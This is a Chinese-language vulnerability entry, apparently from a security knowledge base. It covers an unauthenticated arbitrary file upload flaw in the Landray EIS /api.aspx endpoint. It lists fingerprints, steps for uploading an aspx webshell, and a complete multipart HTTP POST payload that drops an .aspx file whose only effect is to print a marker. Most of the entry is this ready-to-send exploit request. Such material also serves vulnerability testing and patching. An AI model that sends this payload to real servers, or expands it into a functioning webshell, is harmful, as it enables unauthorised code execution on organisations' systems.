---
title: 蓝凌EIS api.aspx 任意文件上传
severity: critical
product: landray-oa
versions: EIS
ports: 80, 8080
keywords: LANDRAY-EIS-UPLOAD, rce, file_upload, 无需认证, 国产, oa, 蓝凌, EIS, api.aspx, landray-oa
entry: 构造包含 aspx webshell 的 multipart 文件上传请求
verified: false
sources: WgpSec AboutSecurity · Vuln/web/landray-oa/LANDRAY-EIS-UPLOAD.md
---

## 指纹

- 蓝凌
- EIS
- api.aspx

## 漏洞描述

蓝凌EIS 平台 api.aspx 接口存在未授权文件上传漏洞，可上传 aspx webshell。

## 影响版本

- EIS

## 前置条件

- 无需认证

## 利用步骤

1. 构造包含 aspx webshell 的 multipart 文件上传请求
2. 向 `/api.aspx` 接口发送上传请求
3. 根据响应获取上传文件路径，访问 webshell 确认执行

## Payload

```http
POST /api.aspx HTTP/1.1
Host: target
Content-Type: multipart/form-data; boundary=----WebKitFormBoundary

------WebKitFormBoundary
Content-Disposition: form-data; name="file"; filename="test.aspx"
Content-Type: application/octet-stream

<%@ Page Language="C#" %><%Response.Write("vuln_test");%>
------WebKitFormBoundary--
```

## 验证方法

上传后访问 webshell 路径确认执行。

## 参考

- 上游条目：WgpSec AboutSecurity `Vuln/web/landray-oa/LANDRAY-EIS-UPLOAD.md`
